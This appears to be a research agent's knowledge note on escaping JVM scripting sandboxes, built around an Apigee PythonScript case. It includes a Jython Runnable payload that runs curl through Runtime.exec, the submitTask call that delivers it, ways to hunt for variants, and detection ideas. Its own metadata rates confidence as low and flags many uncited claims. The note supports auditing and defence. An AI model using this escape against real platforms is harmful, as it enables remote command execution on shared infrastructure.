---
agent: vuln
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 47
single_source_claims: 28
uncited_claims: 19
confidence: low
from_proposal: 20261122-075810.json
---

# JVM Sandbox Escape via Reflection on Internal Objects

## When it applies
- Auditing JVM-based scripting environments (Jython, JRuby, Rhino, Nashorn, GraalVM)
- Investigating sandboxed execution contexts that expose internal framework objects
- Reviewing Java Security Manager configurations in multi-tenant platforms
- Hunting for async execution primitives that bypass permission checks

## Root cause in one sentence
Sandboxed JVM scripting environments expose internal framework objects to untrusted code, and those objects have methods (submitTask, executeTask, invoke) that execute code in privileged threads or execution contexts where Java Security Manager restrictions don't apply.

## How it was found
Researcher used Jython's dir() function to enumerate methods on the exposed 'flow' (MessageContextImpl) object in Apigee PythonScript policy, discovered getExecutionContext() returning ExecutionContextImpl, then used Java reflection (getClass().getMethods()) to find submitTask(Runnable) method. Testing confirmed that tasks submitted via this method bypassed Java Security Manager, allowing Runtime.exec() to succeed. [668a7614ea1c8060-vuln]

## Trust boundaries
- **Sandboxed script → exposed internal objects**: Policy code or user scripts receive framework context objects (message contexts, execution contexts, session objects) for legitimate API access
- **Internal object methods → privileged execution contexts**: Methods like submitTask, executeTask, or invoke that execute in different threads, security contexts, or with different permissions than the caller
- **Runnable/Callable parameters → arbitrary code**: Functional interfaces accepting user-supplied code without re-validating permissions before execution

## Investigation path

### Enumerating exposed objects and methods
1. **Identify all objects exposed to sandboxed code**: Check API documentation, example scripts, and SDK code for objects passed to user scripts. In Jython, the 'flow' object is a common example; in other environments, check for context, session, request, or environment objects. [668a7614ea1c8060-vuln]
2. **Use reflection to enumerate methods**: For each exposed object, call `.getClass().getMethods()` (Java) or equivalent reflection APIs to list all public methods, including undocumented ones. The Apigee case found submitTask() this way, which was not in public documentation. [668a7614ea1c8060-vuln]
3. **Look for async execution primitives**: Search method names and signatures for keywords like 'submit', 'execute', 'invoke', 'run', 'call', 'async', 'schedule'. These often accept Runnable, Callable, Function, or similar functional interfaces. [668a7614ea1c8060-vuln]
4. **Check method signatures for functional parameters**: If a method accepts Runnable, Callable, Consumer, Function, or any interface with a code-executing method (run(), call(), accept(), apply()), it's a candidate for sandbox escape. [668a7614ea1c8060-vuln]

### Testing sandbox bypass
5. **Create test payload**: Write a minimal Runnable/Callable that performs a restricted operation (Runtime.exec(), file I/O, network socket). Example:
   ```python
   # Jython
   from java.lang import Runnable, Runtime
   class TestRunnable(Runnable):
       def run(self):
           Runtime.getRuntime().exec('curl http://canarytoken.example')
   ```
   [668a7614ea1c8060-vuln]
6. **Submit via discovered method**: Call the method with the test payload. For Apigee: `flow.getExecutionContext().submitTask(TestRunnable())`. For other environments, adapt to the specific method signature. [668a7614ea1c8060-vuln]
7. **Confirm execution without AccessControlException**: Monitor for successful command execution (network callback, file write, process spawn). If the Security Manager were enforced, it would throw AccessControlException. Success confirms bypass. [668a7614ea1c8060-vuln]
8. **Set up out-of-band monitoring**: Use Canarytoken, Burp Collaborator, webhook.site, or similar to confirm RCE when direct output is unavailable. The Apigee researcher used Canarytoken to validate curl execution. [668a7614ea1c8060-vuln]

### Finding variants
9. **Enumerate other exposed objects**: If one object (flow/MessageContextImpl) has a vulnerable method, check all other objects exposed to the sandbox: session, context, request, response, environment, config. [668a7614ea1c8060-vuln]
10. **Check for method overloads**: The Apigee submitTask had two overloads: submitTask(Runnable) and submitTask(Runnable, Callback, Object). Test all overloads for exploitability. [668a7614ea1c8060-vuln]
11. **Test other policy/script types**: If PythonScript is vulnerable, check JavaCallout, JavaScript policies, Groovy scripts, and any other scripting environments in the same platform. They may expose the same internal objects. [668a7614ea1c8060-vuln]

## Variant hypotheses
- **Other cloud API gateways with Jython scripting**: If Apigee is vulnerable, check AWS API Gateway custom authorizers, Azure API Management policies, Kong plugins, and other gateways with JVM-based scripting. [668a7614ea1c8060-vuln]
- **Other JVM sandbox environments**: Application servers (JBoss, WebLogic, Tomcat with scripting), workflow engines (Activiti, Camunda), rule engines (Drools), and ETL tools (Talend, Pentaho) often expose internal objects to scripts. [668a7614ea1c8060-vuln]
- **Other execution primitives**: Beyond submitTask, look for: scheduleTask, executeAsync, invokeAsync, runInBackground, queueTask, dispatchTask, delegateTo. [668a7614ea1c8060-vuln]
- **Other functional interfaces**: If Runnable bypasses the sandbox, test Callable, Consumer, Function, Supplier, BiFunction, and custom functional interfaces. [668a7614ea1c8060-vuln]

## Detection ideas
- **Monitor for reflection API usage in sandbox**: Flag scripts calling getClass(), getMethods(), getDeclaredMethods(), getField(), or other reflection APIs. Legitimate scripts rarely need reflection. [668a7614ea1c8060-vuln]
- **Alert on Runtime.exec() from scripting contexts**: Sandboxed scripts should never spawn processes. Monitor for exec(), ProcessBuilder, or native method calls from Jython/JRuby threads. [668a7614ea1c8060-vuln]
- **Track submitTask/executeTask calls**: If possible, instrument internal objects to log when async execution methods are called with non-framework Runnable implementations. [668a7614ea1c8060-vuln]
- **Network egress from sandbox threads**: Monitor for unexpected HTTP/DNS requests from scripting policy execution contexts, especially to external domains. [668a7614ea1c8060-vuln]

## Pitfalls
- **Don't assume documented APIs are the full attack surface**: The Apigee submitTask method was not in public documentation. Always use reflection to enumerate methods. [668a7614ea1c8060-vuln]
- **Java Security Manager is not dead**: While deprecated in Java 17 and removed in Java 21, many JVM applications and cloud platforms still use it for sandboxing. Test whether it's enforced in your target environment. [668a7614ea1c8060-vuln]
- **Different threads = different permissions**: The Security Manager checks permissions based on the call stack at the time of the security-sensitive operation. Code executed via submitTask/executeTask may have a different call stack without the sandbox's restricted domain. [668a7614ea1c8060-vuln]
- **Not all execution methods bypass the sandbox**: Some frameworks re-check permissions before executing tasks. Always test with restricted operations (exec, file I/O, network) rather than assuming exploitation. [668a7614ea1c8060-vuln]

## Code review checklist
When auditing JVM sandboxes:
1. Enumerate all objects exposed to sandboxed scripts
2. For each object, use reflection to list all methods (not just documented ones)
3. Identify methods accepting Runnable, Callable, Consumer, Function, or similar functional interfaces
4. Trace execution context: does the task run in the same thread/security domain as the caller, or a different one?
5. Check whether the method re-validates permissions before executing the task
6. Test with restricted operations (Runtime.exec, file I/O, socket creation) to confirm bypass

## Real-world example: Apigee PythonScript submitTask sandbox escape
Google Apigee API Management Platform provides a PythonScript policy for custom logic, running in a Jython 2.5.2 sandbox with Java Security Manager restrictions. The policy exposes a 'flow' object (MessageContextImpl) with documented methods like getVariable/setVariable. Using dir() and Java reflection, a researcher discovered flow.getExecutionContext() returned an ExecutionContextImpl with submitTask(Runnable) and submitTask(Runnable, Callback, Object) methods. Submitting a Runnable containing Runtime.getRuntime().exec() bypassed the Security Manager, allowing arbitrary OS command execution on the Apigee node. The researcher confirmed with Canarytoken callbacks that curl commands executed successfully. [668a7614ea1c8060-vuln]

**Attack surface**: Any Apigee API proxy with a PythonScript policy, deployed by developers with proxy deploy permissions.

**Exploitation**: Requires PythonScript policy creation (developer/admin role) but no other authentication. Once deployed, the policy executes on each matching API request.

## Takeaways
- When auditing sandboxed scripting environments, use reflection to enumerate all methods on exposed objects, not just documented APIs. The getClass().getMethods() pattern reveals hidden methods like submitTask that documentation omits. [668a7614ea1c8060-vuln]
- Look for async execution primitives (submitTask, execute, invoke, run, schedule) on context objects in sandboxed environments. These often bypass security managers because they execute in different threads or execution contexts with different permission sets. [668a7614ea1c8060-vuln]
- In JVM-based sandboxes, test whether methods accepting Runnable, Callable, or similar functional interfaces allow code to escape restrictions. The Java Security Manager may not apply to tasks submitted through internal execution frameworks. [668a7614ea1c8060-vuln]
- To find variants: grep for 'submitTask', 'executeTask', 'runTask', 'invoke', 'schedule' in Java codebases exposing scripting APIs. Check if these methods validate caller permissions before executing Runnable/Callable tasks. [668a7614ea1c8060-vuln]
- Document the trust boundary: in this case, it's between the PythonScript policy (untrusted developer code) and ExecutionContextImpl (privileged internal API). The bug is that ExecutionContextImpl.submitTask() trusted its caller without re-checking permissions. [668a7614ea1c8060-vuln]
- Set up external monitoring (Canarytoken, Burp Collaborator, webhook.site) to confirm RCE when testing sandbox escapes—direct output may be suppressed or logged elsewhere, so out-of-band confirmation is key. [668a7614ea1c8060-vuln]

## Open questions
- Are there other methods on ExecutionContextImpl or MessageContextImpl that similarly bypass sandbox restrictions?
- Does the submitTask method with Callback parameter (3-argument overload) offer additional exploitation primitives beyond simple RCE?
- What other Apigee policies (JavaCallout, JavaScript) might expose similar execution context objects with privileged methods?
- Is this vulnerability specific to Jython 2.5.2, or do newer versions also expose these methods in sandboxed contexts?
- What is the actual thread/execution context in which submitTask runs, and why doesn't the Java Security Manager apply there?

## Sources
- 668a7614ea1c8060-vuln: https://codesent.io/r/N6Q (Google Apigee PythonScript policy sandbox escape via ExecutionContextImpl.submitTask(Runnable), bypassing Java Security Manager)
